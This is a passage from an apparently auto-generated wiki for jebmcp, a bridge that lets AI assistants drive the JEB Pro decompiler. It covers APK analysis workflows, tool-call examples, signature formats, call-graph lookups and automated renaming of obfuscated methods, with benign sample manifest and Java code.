    ACTIVITIES["Discover Entry Points<br/>(get_all_exported_activities)"]
    SELECT["Select Target Activity/Class"]
    DECOMPILE_CLASS["Decompile Class<br/>(get_class_decompiled_code)"]
    INTROSPECT["Introspect Class Structure<br/>(get_class_methods, get_class_fields)"]
    DECOMPILE_METHOD["Decompile Specific Method<br/>(get_method_decompiled_code)"]
    ANALYZE["Analyze Method Behavior"]
    CALLERS["Find Method Callers<br/>(get_method_callers)"]
    OVERRIDES["Find Method Overrides<br/>(get_method_overrides)"]
    HIERARCHY["Examine Class Hierarchy<br/>(get_superclass, get_interfaces)"]
    FOLLOW["Follow References"]
    COMPLETE["Analysis Complete"]
    
    START --> VERIFY
    VERIFY --> MANIFEST
    MANIFEST --> ACTIVITIES
    ACTIVITIES --> SELECT
    SELECT --> DECOMPILE_CLASS
    DECOMPILE_CLASS --> INTROSPECT
    INTROSPECT --> DECOMPILE_METHOD
    DECOMPILE_METHOD --> ANALYZE
    ANALYZE --> CALLERS
    ANALYZE --> OVERRIDES
    ANALYZE --> HIERARCHY
    CALLERS --> FOLLOW
    OVERRIDES --> FOLLOW
    HIERARCHY --> FOLLOW
    FOLLOW --> DECOMPILE_METHOD
    FOLLOW --> COMPLETE
```

Sources: [server_generated.py:8-303](), [README.md:119-126]()

---

## Step 1: Verify System Connectivity

Before beginning analysis, verify that the FastMCP server can communicate with the JEB plugin's JSON-RPC server.

### Using ping

The `ping` method performs a basic health check:

```python
# Tool call (from client)
ping()

# Expected response
"pong"
```

### Using check_connection

The `check_connection` method provides more detailed status information:

```python
# Tool call (from client)
check_connection()

# Expected response (formatted for readability)
{
  "status": "connected",
  "server": "http://127.0.0.1:16161/mcp",
  "timestamp": "2025-01-15T10:30:00Z"
}
```

If either method fails, verify that:
1. The MCP.py plugin is running in JEB Pro
2. No firewall is blocking localhost port 16161
3. No other application is using port 16161

Sources: [server_generated.py:8-11]()

---

## Step 2: Retrieve the Manifest

The Android manifest contains crucial metadata about the application, including permissions, components (activities, services, receivers), and package information.

```python
# Tool call
get_manifest(filepath="/absolute/path/to/app.apk")

# Returns: XML string of AndroidManifest.xml
```

### Example Manifest Content

```xml
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="com.example.app"
    android:versionCode="1"
    android:versionName="1.0">
    
    <uses-permission android:name="android.permission.INTERNET"/>
    <uses-permission android:name="android.permission.ACCESS_NETWORK_STATE"/>
    
    <application
        android:label="@string/app_name"
        android:icon="@drawable/icon">
        
        <activity android:name=".MainActivity"
                  android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN"/>
                <category android:name="android.intent.category.LAUNCHER"/>
            </intent-filter>
        </activity>
    </application>
</manifest>
```

**Key Information to Extract**:
- **Package name**: Used to construct fully-qualified class signatures
- **Permissions**: Indicates potential security-sensitive operations
- **Exported components**: Potential attack surface or entry points

Sources: [server_generated.py:14-17]()

---

## Step 3: Identify Entry Points

Entry points are components that can be accessed externally. Activities with `android:exported="true"` or with intent filters are common entry points.

### Get All Exported Activities

```python
# Tool call
get_all_exported_activities(filepath="/absolute/path/to/app.apk")

# Returns: List of fully-qualified class signatures
[
    "Lcom/example/app/MainActivity;",
    "Lcom/example/app/SplashActivity;",
    "Lcom/example/app/SettingsActivity;"
]
```

### Count Exported Activities

```python
# Tool call
get_exported_activities_count(filepath="/absolute/path/to/app.apk")

# Returns: Integer count
3
```

### Get Activity by Index

```python
# Tool call
get_an_exported_activity_by_index(filepath="/absolute/path/to/app.apk", index=0)

# Returns: Single class signature string
"Lcom/example/app/MainActivity;"
```

**When to Use Each Method**:
- Use `get_all_exported_activities` when you want to examine all entry points
- Use `get_exported_activities_count` + `get_an_exported_activity_by_index` when iterating programmatically or when the list is very large
- Start with the launcher activity (often at index 0) for initial analysis

Sources: [server_generated.py:20-68]()

---

## Step 4: Decompile and Examine Classes

Once you have identified a target class (e.g., from the exported activities list), decompile it to understand its structure and behavior.

### Decompile Entire Class

```python
# Tool call
get_class_decompiled_code(
    filepath="/absolute/path/to/app.apk",
    class_signature="Lcom/example/app/MainActivity;"
)

# Returns: Java source code string
```

### Example Decompiled Output

```java
package com.example.app;

import android.app.Activity;
import android.os.Bundle;
import android.widget.TextView;

public class MainActivity extends Activity {
    private TextView textView;
    private NetworkManager networkManager;
    
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        this.textView = (TextView) findViewById(R.id.text_view);
        this.networkManager = new NetworkManager();
        loadData();
    }
    
    private void loadData() {
        String data = this.networkManager.fetchData();
        this.textView.setText(data);
    }
}
```

**Analysis Points**:
- Identify fields (`textView`, `networkManager`)
- Note method names and their visibility
- Observe class relationships (extends `Activity`)
- Look for security-sensitive operations (network calls, file I/O)

Sources: [server_generated.py:96-117]()

---

## Step 5: Introspect Class Structure

Before diving into specific methods, understand the class structure by retrieving its methods, fields, superclass, and interfaces.

### Signature Format Diagram

```mermaid
graph LR
    PKG["Package<br/>Lcom/example/app/"]
    CLASS["Class<br/>Lcom/example/app/MainActivity;"]
    METHOD["Method<br/>Lcom/example/app/MainActivity;->onCreate(Landroid/os/Bundle;)V"]
    FIELD["Field<br/>Lcom/example/app/MainActivity;->textView:Landroid/widget/TextView;"]
    
    PKG -->|"Add class name + semicolon"| CLASS
    CLASS -->|"Add -> + method name + parameters + return"| METHOD
    CLASS -->|"Add -> + field name + colon + type"| FIELD
```

### Get Class Methods

```python
# Tool call
get_class_methods(
    filepath="/absolute/path/to/app.apk",
    class_signature="Lcom/example/app/MainActivity;"
)

# Returns: List of method signatures
[
    "Lcom/example/app/MainActivity;->onCreate(Landroid/os/Bundle;)V",
    "Lcom/example/app/MainActivity;->loadData()V",
    "Lcom/example/app/MainActivity;->onDestroy()V"
]
```

### Get Class Fields

```python
# Tool call
get_class_fields(
    filepath="/absolute/path/to/app.apk",
    class_signature="Lcom/example/app/MainActivity;"
)

# Returns: List of field signatures
[
    "Lcom/example/app/MainActivity;->textView:Landroid/widget/TextView;",
    "Lcom/example/app/MainActivity;->networkManager:Lcom/example/app/NetworkManager;"
]
```

### Get Superclass

```python
# Tool call
get_superclass(
    filepath="/absolute/path/to/app.apk",
    class_signature="Lcom/example/app/MainActivity;"
)

# Returns: List with single superclass signature
[
    "Landroid/app/Activity;"
]
```

### Get Interfaces

```python
# Tool call
get_interfaces(
    filepath="/absolute/path/to/app.apk",
    class_signature="Lcom/example/app/NetworkManager;"
)

# Returns: List of interface signatures
[
    "Lcom/example/app/IDataProvider;",
    "Ljava/io/Serializable;"
]
```

Sources: [server_generated.py:154-208]()

---

## Step 6: Decompile Specific Methods

After identifying methods of interest through introspection, decompile them individually for detailed analysis.

```python
# Tool call
get_method_decompiled_code(
    filepath="/absolute/path/to/app.apk",
    method_signature="Lcom/example/app/MainActivity;->loadData()V"
)

# Returns: Java source code for the method
```

### Example Method Decompilation

```java
private void loadData() {
    String data = this.networkManager.fetchData();
    this.textView.setText(data);
}
```

**Key Observations**:
- The method calls `NetworkManager.fetchData()`
- The result is displayed via `TextView.setText()`
- This is a potential security concern if `fetchData()` retrieves untrusted data

**Next Steps**:
1. Decompile `NetworkManager.fetchData()` to understand data source
2. Find callers of `loadData()` to understand when it executes
3. Check for input validation or sanitization

Sources: [server_generated.py:71-93]()

---

## Step 7: Analyze Call Relationships

Understanding where methods are called from (callers) and what they override helps trace execution paths and identify critical code.

### Find Method Callers

```python
# Tool call
get_method_callers(
    filepath="/absolute/path/to/app.apk",
    method_signature="Lcom/example/app/NetworkManager;->fetchData()Ljava/lang/String;"
)

# Returns: List of tuples (caller_signature, call_location)
[
    ("Lcom/example/app/MainActivity;->loadData()V", "MainActivity.java:23"),
    ("Lcom/example/app/SettingsActivity;->refreshData()V", "SettingsActivity.java:45")
]
```

### Find Method Overrides

```python
# Tool call
get_method_overrides(
    filepath="/absolute/path/to/app.apk",
    method_signature="Lcom/example/app/MainActivity;->onCreate(Landroid/os/Bundle;)V"
)

# Returns: List of tuples (override_signature, location)
[
    ("Landroid/app/Activity;->onCreate(Landroid/os/Bundle;)V", "Activity.java:1234")
]
```

### Call Graph Visualization

```mermaid
graph TB
    CALLER1["MainActivity.loadData()"]
    CALLER2["SettingsActivity.refreshData()"]
    TARGET["NetworkManager.fetchData()"]
    CALLEE1["HttpClient.get()"]
    CALLEE2["JsonParser.parse()"]
    
    CALLER1 -->|"calls"| TARGET
    CALLER2 -->|"calls"| TARGET
    TARGET -->|"calls"| CALLEE1
    TARGET -->|"calls"| CALLEE2
```

**Analysis Strategy**:
- **Callers**: Identify who invokes the method (upstream analysis)
- **Overrides**: Understand inheritance relationships (design pattern analysis)
- **Callees**: Identify what the method invokes (downstream analysis - requires iterative decompilation)

Sources: [server_generated.py:120-151]()

---

## Step 8: Follow Cross-References

The following diagram illustrates a complete analysis workflow that follows references across the codebase:

```mermaid
sequenceDiagram
    participant User
    participant jebmcp as "jebmcp API"
    participant JEB as "JEB Pro"
    
    User->>jebmcp: get_all_exported_activities(app.apk)
    jebmcp->>JEB: Load APK and parse manifest
    JEB-->>User: ["Lcom/example/app/MainActivity;"]
    
    User->>jebmcp: get_class_decompiled_code(MainActivity)
    JEB-->>User: Full class source code
    
    Note over User: Identify interesting method:<br/>loadData()
    
    User->>jebmcp: get_method_decompiled_code(loadData)
    JEB-->>User: Method source code
    
    Note over User: Notice call to<br/>NetworkManager.fetchData()
    
    User->>jebmcp: get_method_callers(fetchData)
    JEB-->>User: [(MainActivity.loadData, line 23),<br/>(SettingsActivity.refreshData, line 45)]
    
    User->>jebmcp: get_class_decompiled_code(NetworkManager)
    JEB-->>User: NetworkManager source code
    
    Note over User: Identify security vulnerability<br/>or suspicious behavior
    
    User->>jebmcp: get_method_callers(vulnerable_method)
    JEB-->>User: List of all callers
    
    Note over User: Complete security assessment
```

Sources: [server_generated.py:120-151]()

---

## Common Analysis Patterns

### Pattern 1: Entry Point to Vulnerability

1. Get exported activities → Find public entry points
2. Decompile entry activity → Understand initialization
3. Get class methods → Identify event handlers
4. Decompile event handlers → Find user-controlled inputs
5. Get method callers → Trace data flow
6. Identify security-sensitive sinks (file I/O, SQL, network)

### Pattern 2: Inheritance Analysis

1. Get superclass → Understand base implementation
2. Get interfaces → Identify contracts
3. Get method overrides → Find specialized behavior
4. Decompile overridden methods → Compare implementations

### Pattern 3: Component Discovery

1. Get manifest → List all components
2. For each component:
   - Get class decompiled code
   - Get class methods
   - Get class fields
3. Build component interaction map

Sources: [README.md:119-126]()

---

## Working with Signature Formats

All jebmcp APIs use **Java-style internal addresses** for identifying code elements. Understanding this format is critical for successful API usage.

### Signature Format Reference Table

| Element | Format | Example |
|---------|--------|---------|
| **Package** | `Lpackage/path/` | `Lcom/example/app/` |
| **Class** | `Lpackage/path/ClassName;` | `Lcom/example/app/MainActivity;` |
| **Method** | `Lclass;->methodName(params)returnType` | `Lcom/example/app/MainActivity;->onCreate(Landroid/os/Bundle;)V` |
| **Field** | `Lclass;->fieldName:type` | `Lcom/example/app/MainActivity;->textView:Landroid/widget/TextView;` |

### Type Descriptors

| Java Type | Descriptor | Example |
|-----------|-----------|---------|
| `void` | `V` | Return type for methods |
| `boolean` | `Z` | `Z` |
| `byte` | `B` | `B` |
| `char` | `C` | `C` |
| `short` | `S` | `S` |
| `int` | `I` | `I` |
| `long` | `J` | `J` |
| `float` | `F` | `F` |
| `double` | `D` | `D` |
| `Object` | `Lpackage/ClassName;` | `Ljava/lang/String;` |
| `Array` | `[type` | `[I` (int array), `[Ljava/lang/String;` (String array) |

### Building Signatures from Components

```mermaid
graph LR
    PACKAGE["Package:<br/>com.example.app"]
    CLASS["Class Name:<br/>MainActivity"]
    METHOD["Method Name:<br/>onCreate"]
    PARAMS["Parameters:<br/>(Bundle)"]
    RETURN["Return:<br/>void"]
    
    PACKAGE -->|"Convert: com/example/app"| STEP1["Lcom/example/app/"]
    STEP1 -->|"Add class name"| STEP2["Lcom/example/app/MainActivity"]
    STEP2 -->|"Add semicolon"| CLASS_SIG["Lcom/example/app/MainActivity;"]
    CLASS_SIG -->|"Add ->"| STEP3["Lcom/example/app/MainActivity;->"]
    STEP3 -->|"Add method name"| STEP4["Lcom/example/app/MainActivity;->onCreate"]
    METHOD -->|" "| STEP4
    STEP4 -->|"Convert params"| STEP5["...->onCreate(Landroid/os/Bundle;)"]
    STEP5 -->|"Add return type"| METHOD_SIG["...->onCreate(Landroid/os/Bundle;)V"]
```

**Important Notes**:
- Class signatures always end with semicolon (`;`)
- Package paths use forward slashes (`/`), not dots (`.`)
- Method parameters are enclosed in parentheses with no spaces
- Array types use square brackets before the element type
- For full details, see [Signature Format Reference](#4.7)

Sources: [server_generated.py:80-86](), [server_generated.py:104-109]()

---

## Performance Considerations

### APK Caching

The JEB plugin maintains a cache of up to **10 loaded APK artifacts** using a FIFO queue. Understanding this behavior helps optimize analysis workflows:

| Scenario | Behavior |
|----------|----------|
| **Same APK, multiple calls** | APK remains loaded in cache; subsequent calls are fast |
| **11th different APK loaded** | Oldest APK is unloaded; new APK is loaded and analyzed |
| **Analyzing small set of APKs** | Keep count ≤ 10 for optimal performance |
| **Batch processing many APKs** | Expect delays every 10 APKs as cache evicts |

### Timeouts

Client configurations typically set a **1800-second (30-minute) timeout** for MCP operations. This generous timeout accounts for:
- Initial APK loading and parsing
- Complex decompilation operations
- Large methods with thousands of lines of code
- Multiple nested cross-reference lookups

Sources: [README.md:63]()

---

## Real-World Example: Chinese-Language Workflow

The README includes a Chinese-language example demonstrating a typical analysis and refactoring workflow:

```text
1. 连接MCP JEB                           (Connect to MCP JEB)
2. 分析D:\xxx.apk 应用的                  (Analyze the MainActivity class in D:\xxx.apk)
   Lnet/xxx/MainActivity; 类的功能
3. 根据功能重命名所有方法名小于3个字符的名称    (Rename all methods with names < 3 characters based on functionality)
4. 如果调用了其他类的方法，分析相应的类功能，    (If other classes' methods are called, analyze those classes
   并重命名方法名小于3个字符的名称              and rename methods with names < 3 characters)
5. 输出分析过程                            (Output the analysis process)
```

This workflow demonstrates:
1. **Connection verification** using `check_connection`
2. **Class analysis** using `get_class_decompiled_code`
3. **Method introspection** using `get_class_methods`
4. **Refactoring** using `rename_method_name` (see [Automated Refactoring](#7.2))
5. **Cross-reference following** using `get_method_callers` to find related classes
6. **Iterative analysis** repeating steps 2-4 for discovered classes

Sources: [README.md:119-126]()

---

## Troubleshooting Common Issues

### Issue: "APK not found" or "Failed to load APK"

**Cause**: Relative path or incorrect path format

**Solution**: Always use absolute paths:
- ✅ Correct: `D:\samples\app.apk` (Windows)
- ✅ Correct: `/home/user/samples/app.apk` (Linux)
- ❌ Incorrect: `./app.apk`
- ❌ Incorrect: `samples/app.apk`

### Issue: "Invalid signature format"

**Cause**: Incorrect signature syntax

**Solution**: Verify signature format:
- Class must end with semicolon: `Lcom/example/Foo;`
- Method must include parameters and return type: `Lcom/example/Foo;->bar(I)V`
- Use `/` not `.` in package paths

### Issue: "Method not found"

**Cause**: Signature doesn't match any method in the class

**Solution**: 
1. Use `get_class_methods` to list all available methods
2. Copy the exact signature from the list
3. Verify the class signature is correct first

### Issue: Slow decompilation

**Cause**: Large method or complex control flow

**Solution**:
- This is expected behavior; JEB performs sophisticated analysis
- Ensure the 1800-second timeout is configured
- Consider analyzing smaller methods first
- Check APK cache status (may be loading new APK)

For more troubleshooting information, see [Connection Issues](#8.1) and [API Call Failures](#8.3).

Sources: [server_generated.py:15-17](), [server_generated.py:80-90]()

---

# Page: Automated Refactoring

# Automated Refactoring

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.roo/mcp.json](.roo/mcp.json)
- [README.md](README.md)

</details>



This page demonstrates how to use jebmcp's refactoring operations to programmatically rename classes, methods, and fields in Android APK files. It includes a complete workflow example showing how AI assistants like RooCode can analyze code functionality and automatically apply meaningful names.

For detailed API signatures of refactoring methods, see [Refactoring Operations](#4.6). For class structure analysis methods used during refactoring workflows, see [Class Introspection](#4.5) and [Code Analysis and Navigation](#4.4).

## Available Refactoring Operations

The jebmcp system exposes three core refactoring operations that modify the decompiled representation of an APK:

| Method | Purpose | Modifies |
|--------|---------|----------|
| `rename_class_name` | Changes the package and class name | Class declarations, references, imports |
| `rename_method_name` | Changes a method's identifier | Method signatures, call sites |
| `rename_field_name` / `rename_class_field` | Changes a field's identifier | Field declarations, access sites |

All refactoring operations operate on the internal Java signature format (see [Signature Format Reference](#4.7)) and apply changes persistently within JEB Pro's project state. The operations do not modify the original APK file directly; changes are maintained in JEB's decompilation database.

**Sources:** [README.md:119-126](), [.roo/mcp.json:28-30,47-49]()

## Refactoring Workflow Architecture

Automated refactoring in jebmcp follows a three-phase pattern: **Analyze → Decide → Rename**. This workflow is typically orchestrated by an AI assistant that can understand code semantics and suggest meaningful names.

```mermaid
graph TB
    Start["Start: Target APK loaded in JEB"]
    
    subgraph "Phase 1: Analysis"
        GetClass["get_class_decompiled_code()<br/>Retrieve class source"]
        GetMethods["get_class_methods()<br/>List all methods"]
        GetFields["get_class_fields()<br/>List all fields"]
        Analyze["AI Assistant analyzes<br/>code functionality"]
    end
    
    subgraph "Phase 2: Decision"
        FilterShort["Filter items with<br/>short/meaningless names"]
        GetCallers["get_method_callers()<br/>Understand context"]
        GetOverrides["get_method_overrides()<br/>Check inheritance"]
        DetermineName["AI generates<br/>meaningful names"]
    end
    
    subgraph "Phase 3: Refactoring"
        RenameClass["rename_class_name()<br/>Update class"]
        RenameMethod["rename_method_name()<br/>Update methods"]
        RenameField["rename_field_name()<br/>Update fields"]
        Verify["get_class_decompiled_code()<br/>Verify changes"]
    end
    
    Start --> GetClass
    GetClass --> GetMethods
    GetMethods --> GetFields
    GetFields --> Analyze
    
    Analyze --> FilterShort
    FilterShort --> GetCallers
    GetCallers --> GetOverrides
    GetOverrides --> DetermineName
    
    DetermineName --> RenameMethod
    RenameMethod --> RenameField
    RenameField --> RenameClass
    RenameClass --> Verify
    
    Verify --> End["End: Refactored code"]
```

**Title:** Three-Phase Automated Refactoring Workflow

This architecture allows AI assistants to iteratively improve code readability by:
1. Understanding what the code does through decompilation
2. Identifying poorly-named elements using heuristics (e.g., single-letter names, names shorter than 3 characters)
3. Applying refactoring operations to replace obfuscated names with semantic ones

**Sources:** [README.md:119-126]()

## RooCode Example: Semantic Method Renaming

The README includes a Chinese-language workflow that demonstrates the complete refactoring cycle. This example shows how to connect RooCode to jebmcp, analyze an APK, and systematically rename short method names based on their functionality.

### Workflow Steps

The following workflow was originally provided in Chinese in the README and represents a typical automated refactoring session:

```
1. 连接MCP JEB (Connect to MCP JEB)
2. 分析D:\xxx.apk 应用的 Lnet/xxx/MainActivity; 类的功能
   (Analyze the functionality of the Lnet/xxx/MainActivity; class in D:\xxx.apk)
3. 根据功能重命名所有方法名小于3个字符的名称
   (Rename all method names with fewer than 3 characters based on functionality)
4. 如果调用了其他类的方法，分析相应的类功能，并重命名方法名小于3个字符的名称
   (If other classes' methods are called, analyze their functionality and rename method names with fewer than 3 characters)
5. 输出分析过程
   (Output the analysis process)
```

This workflow demonstrates **transitive refactoring**: starting from a single class (`MainActivity`), the AI assistant recursively follows method calls to analyze and rename related code across multiple classes.

**Sources:** [README.md:119-126]()

### Detailed Step-by-Step Execution

The following sequence diagram shows the API calls executed during the RooCode example workflow:

```mermaid
sequenceDiagram
    participant User as RooCode User
    participant AI as RooCode AI Assistant
    participant MCP as FastMCP Server
    participant JEB as MCP.py Plugin
    
    Note over User,JEB: Step 1: Connection verification
    User->>AI: "Connect to MCP JEB"
    AI->>MCP: check_connection()
    MCP->>JEB: JSON-RPC: ping()
    JEB-->>MCP: {"result": "pong"}
    MCP-->>AI: Connection successful
    
    Note over User,JEB: Step 2: Initial analysis
    User->>AI: "Analyze Lnet/xxx/MainActivity;"
    AI->>MCP: get_class_decompiled_code(apk_path, "Lnet/xxx/MainActivity;")
    MCP->>JEB: JSON-RPC: get_class_decompiled_code
    JEB-->>MCP: {"result": "public class MainActivity {...}"}
    MCP-->>AI: Decompiled source code
    
    AI->>MCP: get_class_methods(apk_path, "Lnet/xxx/MainActivity;")
    MCP->>JEB: JSON-RPC: get_class_methods
    JEB-->>MCP: {"result": ["a()V", "b(Ljava/lang/String;)I", "onCreate(...)V"]}
    MCP-->>AI: Method list
    
    Note over AI: AI analyzes code and finds:<br/>- a() appears to validate input<br/>- b() appears to calculate score
    
    Note over User,JEB: Step 3: Rename short method names
    AI->>MCP: rename_method_name(apk_path, "Lnet/xxx/MainActivity;->a()V", "validateInput")
    MCP->>JEB: JSON-RPC: rename_method_name
    JEB->>JEB: DecompilerHelper.rename_method()
    JEB-->>MCP: {"result": "Method renamed successfully"}
    MCP-->>AI: Rename successful
    
    AI->>MCP: rename_method_name(apk_path, "Lnet/xxx/MainActivity;->b(Ljava/lang/String;)I", "calculateScore")
    MCP->>JEB: JSON-RPC: rename_method_name
    JEB->>JEB: DecompilerHelper.rename_method()
    JEB-->>MCP: {"result": "Method renamed successfully"}
    MCP-->>AI: Rename successful
    
    Note over User,JEB: Step 4: Transitive analysis
    AI->>MCP: get_method_callers(apk_path, "Lnet/xxx/MainActivity;->validateInput()V")
    MCP->>JEB: JSON-RPC: get_method_callers
    JEB-->>MCP: {"result": ["Lnet/yyy/Helper;->c()V"]}
    MCP-->>AI: Caller list
    
    Note over AI: Detects call to Helper.c(),<br/>recursively analyze Helper class
    
    AI->>MCP: get_class_decompiled_code(apk_path, "Lnet/yyy/Helper;")
    MCP->>JEB: JSON-RPC: get_class_decompiled_code
    JEB-->>MCP: {"result": "public class Helper {...}"}
    MCP-->>AI: Helper source code
    
    AI->>MCP: rename_method_name(apk_path, "Lnet/yyy/Helper;->c()V", "performNetworkRequest")
    MCP->>JEB: JSON-RPC: rename_method_name
    JEB-->>MCP: {"result": "Method renamed successfully"}
    MCP-->>AI: Rename successful
    
    Note over User,JEB: Step 5: Output analysis
    AI->>User: Report:<br/>- Renamed MainActivity.a → validateInput<br/>- Renamed MainActivity.b → calculateScore<br/>- Renamed Helper.c → performNetworkRequest
```

**Title:** Sequence of API Calls in RooCode Automated Refactoring Example

**Sources:** [README.md:119-126](), [.roo/mcp.json:28-30]()

## Configuration Requirements

For automated refactoring to work seamlessly, the AI assistant must be authorized to call both analysis and refactoring methods without user confirmation. The RooCode configuration demonstrates this permissive setup:

| Configuration Field | Methods Included |
|---------------------|------------------|
| `autoApprove` | All 16 methods including `rename_class_name`, `rename_method_name`, `rename_field_name` |
| `alwaysAllow` | Nearly identical list, includes `rename_class_field` variant |
| `timeout` | 1800 seconds (30 minutes) to accommodate large refactoring sessions |

This configuration allows RooCode to perform iterative analysis and refactoring operations without interrupting the user for each API call. The long timeout is necessary because:
- Decompiling multiple classes takes time
- AI reasoning about semantic names requires multiple round trips
- Transitive refactoring may touch dozens of methods across many classes

**Sources:** [.roo/mcp.json:11-50]()

## Practical Refactoring Patterns

### Pattern 1: Short Name Detection and Replacement

The most common refactoring pattern targets obfuscated code with minimal identifiers:

```mermaid
graph LR
    GetMethods["get_class_methods()"]
    Filter["Filter where<br/>name.length < 3"]
    Analyze["get_method_decompiled_code()<br/>for each short name"]
    Rename["rename_method_name()<br/>with semantic name"]
    
    GetMethods --> Filter
    Filter --> Analyze
    Analyze --> Rename
```

**Title:** Short Name Refactoring Pattern

This pattern is particularly effective for Android APKs processed by ProGuard or R8, which commonly shorten method names to single letters like `a()`, `b()`, `c()`.

### Pattern 2: Contextual Transitive Refactoring

The RooCode example demonstrates a more sophisticated pattern where refactoring propagates through call relationships:

```mermaid
graph TB
    Start["Target method identified"]
    AnalyzeMethod["Analyze method semantics"]
    RenameMethod["Rename method"]
    GetCallers["get_method_callers()"]
    HasCallers{"Callers<br/>exist?"}
    FilterCallers["Filter callers with<br/>short names"]
    HasShortCallers{"Short names<br/>found?"}
    AnalyzeCaller["Analyze caller context"]
    RenameCaller["Rename caller method"]
    Done["Done"]
    
    Start --> AnalyzeMethod
    AnalyzeMethod --> RenameMethod
    RenameMethod --> GetCallers
    GetCallers --> HasCallers
    HasCallers -->|Yes| FilterCallers
    HasCallers -->|No| Done
    FilterCallers --> HasShortCallers
    HasShortCallers -->|Yes| AnalyzeCaller
    HasShortCallers -->|No| Done
    AnalyzeCaller --> RenameCaller
    RenameCaller --> GetCallers
```

**Title:** Transitive Refactoring Pattern with Call Graph Traversal

This pattern ensures that not only the target class but also related code receives meaningful names, creating a more comprehensible codebase.

**Sources:** [README.md:121-126]()

### Pattern 3: Field and Method Coordination

When refactoring classes with fields and methods that interact, coordinate naming to maintain semantic consistency:

```mermaid
graph LR
    subgraph "Analysis Phase"
        GetFields["get_class_fields()"]
        GetMethods["get_class_methods()"]
        AnalyzeCode["get_class_decompiled_code()"]
    end
    
    subgraph "Decision Phase"
        IdentifyRelations["Identify field-method<br/>relationships"]
        GenerateNames["Generate coordinated<br/>name scheme"]
    end
    
    subgraph "Refactoring Phase"
        RenameFields["rename_field_name()<br/>for all fields"]
        RenameMethods["rename_method_name()<br/>for related methods"]
    end
    
    GetFields --> IdentifyRelations
    GetMethods --> IdentifyRelations
    AnalyzeCode --> IdentifyRelations
    IdentifyRelations --> GenerateNames
    GenerateNames --> RenameFields
    RenameFields --> RenameMethods
```

**Title:** Coordinated Field and Method Refactoring Pattern

For example, if a field `f` is identified as a `userId`, and method `g()` is identified as a getter for that field, rename both to `userId` and `getUserId()` respectively to maintain naming conventions.

## Technical Considerations

### Signature Format Requirements

All refactoring operations require exact Java internal signatures. Before calling refactoring methods:

1. Use `get_class_methods()` or `get_class_fields()` to obtain the precise signature
2. Do not attempt to construct signatures manually
3. Preserve the full signature including parameters and return types

For method signatures, the format is: `Lpackage/Class;->methodName(params)returnType`

Example from the workflow:
```
Input signature:  "Lnet/xxx/MainActivity;->a()V"
New name:         "validateInput"
Resulting call:   rename_method_name(apk_path, "Lnet/xxx/MainActivity;->a()V", "validateInput")
```

**Sources:** [README.md:122-123]()

### Operation Atomicity

Each `rename_*` operation is atomic within JEB Pro's decompilation database:
- Changes are applied immediately to the loaded artifact
- All references are updated automatically by JEB's refactoring engine
- No explicit "save" or "commit" operation is needed
- Changes persist in the JEB project file

However, if the APK is reloaded (artifact cache eviction or JEB restart), changes may be lost unless the JEB project file is saved. The jebmcp plugin does not automatically save JEB projects.

### Performance Characteristics

Refactoring operations on large methods or frequently-referenced classes can take significant time:

| Operation Type | Typical Duration | Reason |
|----------------|------------------|--------|
| Rename single method | < 1 second | Simple signature update |
| Rename frequently-called method | 5-30 seconds | Must update all call sites |
| Rename class | 10-60 seconds | Must update package structure, imports, all references |
| Rename field in large class | 5-20 seconds | Must update all field accesses |

The 1800-second timeout in client configurations accommodates workflows that rename dozens of elements in sequence.

**Sources:** [.roo/mcp.json:11]()

## Error Handling and Recovery

Common errors during automated refactoring:

| Error Condition | Symptom | Recovery Strategy |
|----------------|---------|-------------------|
| Invalid signature | `"Method not found"` error | Re-query with `get_class_methods()` to get exact signature |
| Name conflict | `"Name already exists"` error | Generate alternative name with suffix (`_2`, `_alt`, etc.) |
| APK not loaded | Connection error or empty response | Call `get_manifest()` first to ensure artifact is loaded |
| JEB busy | Timeout or slow response | Wait for current decompilation to complete before retry |

The AI assistant should implement retry logic with exponential backoff for transient errors, particularly when performing batch refactoring operations that stress JEB's decompilation engine.

**Sources:** [README.md:111-117]()

## Integration with Other Tools

Automated refactoring works best when combined with other jebmcp capabilities:

| Analysis Method | Refactoring Use Case |
|-----------------|----------------------|
| `get_method_callers()` | Identify high-value methods to rename (frequently called = high impact) |
| `get_method_overrides()` | Ensure consistent naming across inheritance hierarchy |
| `get_superclass()`, `get_interfaces()` | Respect naming conventions from framework classes |
| `get_class_methods()`, `get_class_fields()` | Build comprehensive refactoring plan before execution |
| `get_class_decompiled_code()` | Verify refactoring results by inspecting updated source |

For complete API documentation of these methods, see [Code Analysis and Navigation](#4.4) and [Class Introspection](#4.5).

**Sources:** [README.md:119-126](), [.roo/mcp.json:13-50]()

---

# Page: Call Graph Analysis

# Call Graph Analysis

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [jeb-mcp/src/jeb_mcp/MCP.py](jeb-mcp/src/jeb_mcp/MCP.py)
- [jeb-mcp/src/jeb_mcp/server_generated.py](jeb-mcp/src/jeb_mcp/server_generated.py)

</details>



This page demonstrates how to use jebmcp to analyze method call relationships and inheritance hierarchies in Android APK files. Call graph analysis helps understand code execution paths by identifying which methods call a target method (callers) and which methods override it in a class hierarchy (overrides).

For general APK analysis workflows, see [Analyzing an APK](#7.1). For refactoring operations after analysis, see [Automated Refactoring](#7.2). For API signature format requirements, see [Signature Format Reference](#4.7).

## Overview of Call Graph Operations

The system provides two primary operations for call graph analysis:

| Operation | Purpose | Returns |
|-----------|---------|---------|
| `get_method_callers` | Find all locations that call a specific method | List of (address, detail) tuples |
| `get_method_overrides` | Find all methods that override a base method | List of (address, detail) tuples |

Both operations use JEB Pro's built-in cross-reference analysis capabilities through the Actions API. The results include both the address (method signature) and contextual details about each reference.

Sources: [jeb-mcp/src/jeb_mcp/server_generated.py:120-151]()

## API Methods

### get_method_callers

```python
get_method_callers(
    filepath: str,           # Absolute path to APK file
    method_signature: str    # Fully-qualified signature, e.g. "Lcom/abc/Foo;->bar()V"
) -> list[(str, str)]       # Returns list of (caller_signature, detail) tuples
```

This method identifies all locations in the APK where the specified method is invoked. It queries JEB's cross-reference database using `Actions.QUERY_XREFS`.

**Implementation Details:**

The method performs these steps:
1. Loads the APK using `getOrLoadApk(filepath)`
2. Retrieves the DEX unit and locates the target method
3. Creates an `ActionXrefsData` object to store results
4. Executes `Actions.QUERY_XREFS` on the method's item ID
